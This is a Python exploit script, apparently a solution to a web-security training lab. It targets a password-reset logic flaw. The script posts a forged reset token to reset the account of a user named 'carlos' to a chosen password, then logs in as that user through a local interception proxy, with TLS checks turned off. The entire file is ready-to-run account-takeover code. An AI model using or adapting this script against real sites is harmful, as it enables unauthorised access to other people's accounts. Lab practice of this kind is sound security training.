import requests
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def access_carlos_account(s, url):
    # Request Carlos password
    print(f"(+) Resetting Carlos's password...")
    password_reset_url = url + "/forgot-password?temp-forgot-password-token=x"
    password_reset_data = {'temp-forgot-password-token': 'x', 'username': 'carlos', 'new-password-1': 'password', 'new-password-2': 'password'}
    request = s.post(password_reset_url, data=password_reset_data, allow_redirects=False, verify=False, proxies=proxies)

    # Access Cralos account with new password
    print("(+) Accessing Carlos account...")
    login_url = url + "/login"
    login_data = {'username': 'carlos', 'password': 'password'}
    requests = s.post(login_url, data=login_data, verify=False, proxies=proxies)

    if "Log out" in requests.text:
        print("(+) Login Successful")
    else:
        print("(-) Exploit Failed")
        sys.exit(-1)

def main():
    if len(sys.argv) != 2:
        print(f"(+) Usage: {sys.argv[0]} <url>")
        print(f"(+) Example: {sys.argv[0]} www.example.com")
        sys.exit(-1)

    session = requests.Session()
    url = sys.argv[1]

    access_carlos_account(session, url)

if __name__ == '__main__':
    main()